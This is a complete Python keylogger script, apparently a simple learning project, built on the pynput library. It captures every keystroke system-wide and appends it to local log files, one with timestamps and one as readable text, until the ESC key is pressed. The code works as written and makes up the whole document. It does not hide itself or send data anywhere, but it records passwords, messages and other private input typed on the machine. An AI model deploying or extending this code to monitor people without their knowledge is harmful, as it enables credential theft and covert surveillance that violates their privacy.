from pynput.keyboard import Listener, Key
from datetime import datetime

# Output files
timestamp_file = "timestamp_log.txt"
clean_file = "clean_log.txt"

def format_key(key):
    """Convert raw keystrokes into readable text."""
    key = str(key).replace("'", "")

    if key == "Key.space":
        return " "
    elif key == "Key.enter":
        return "\n"
    elif key == "Key.tab":
        return "\t"
    elif key == "Key.backspace":
        return "[BACKSPACE]"
    elif key.startswith("Key."):
        return f"[{key.upper()}]"
    else:
        return key

def write_timestamp_log(key):
    """Log each key with timestamp."""
    key_str = format_key(key)
    with open(timestamp_file, "a") as f:
        f.write(f"{datetime.now()} - {key_str}\n")

def write_clean_log(key):
    """Write clean readable keystrokes (no timestamps)."""
    key_str = format_key(key)
    with open(clean_file, "a") as f:
        f.write(key_str)

def on_press(key):
    """When any key is pressed."""
    write_timestamp_log(key)
    write_clean_log(key)

    # STOP the keylogger when ESC is pressed
    if key == Key.esc:
        print("\n[INFO] Keylogger stopped by ESC key.\n")
        return False   # This stops the Listener

# Start the listener
print("Keylogger is running... Press ESC to stop.\n")

with Listener(on_press=on_press) as listener:
    listener.join()
